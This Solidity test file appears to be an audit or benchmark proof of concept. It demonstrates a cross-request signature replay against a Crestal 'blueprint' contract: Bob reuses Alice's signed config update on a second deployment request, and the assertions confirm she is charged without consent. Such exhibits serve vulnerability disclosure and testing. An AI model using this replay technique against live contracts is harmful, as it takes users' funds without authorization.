// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L04_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    uint256 internal constant COST = 1e18;
    string internal constant CFG = "configV1";
    string internal constant SIG_URL = "app.crestal.network";

    function _adminSetup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _aliceCreateAgent() private returns (bytes32 reqA) {
        mockToken.mint(alice, 10 * COST);
        vm.startPrank(alice);
        mockToken.approve(address(blueprint), 10 * COST);
        reqA = blueprint.createAgentWithToken(projectId, "proposal", dummyAddress, "https://worker", address(mockToken));
        vm.stopPrank();
    }

    function _workerPickAndProve(bytes32 req) private {
        vm.startPrank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, req);
        blueprint.submitProofOfDeployment(projectId, req, "proof1");
        vm.stopPrank();
    }

    function exploit() internal override {
        alice = vm.addr(0xA11CE);
        bob = vm.addr(0xB0B);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // ---- realistic state ----
        _adminSetup();
        bytes32 reqA = _aliceCreateAgent();
        _workerPickAndProve(reqA);

        // Alice's first (legitimate) signed config update -> produces the replayable signature
        (bytes memory sig,) = generateSignature(projectId, CFG, SIG_URL);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqA, CFG, sig);

        // ---- try to obtain a SECOND deployment requestID under the SAME project ----
        vm.prank(alice);
        blueprint.upgradeProject(projectId);
        bytes32 reqB;
        bool created;
        vm.startPrank(alice);
        try blueprint.createProjectIDAndDeploymentRequest(projectId, "proposal2", "https://worker") returns (bytes32 r) {
            reqB = r;
            created = true;
        } catch {}
        vm.stopPrank();
        assertTrue(created, "cannot create a second deployment request under the same project");

        // worker picks up request B so its status is not Issued
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqB);

        // ---- attack: Bob replays Alice's signature but targets requestID B ----
        uint256 balBefore = mockToken.balanceOf(alice);
        bytes memory data = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfigWithSig.selector,
            address(mockToken), projectId, reqB, CFG, sig
        );
        bool ok = _bypass("replaySigOnOtherRequestID", address(blueprint), data);
        assertTrue(ok, "cross-requestID signature replay was blocked");

        // Alice was charged the update cost for a request she never signed an update for
        assertEq(mockToken.balanceOf(alice), balBefore - COST, "alice not charged for replayed update on request B");
    }
}
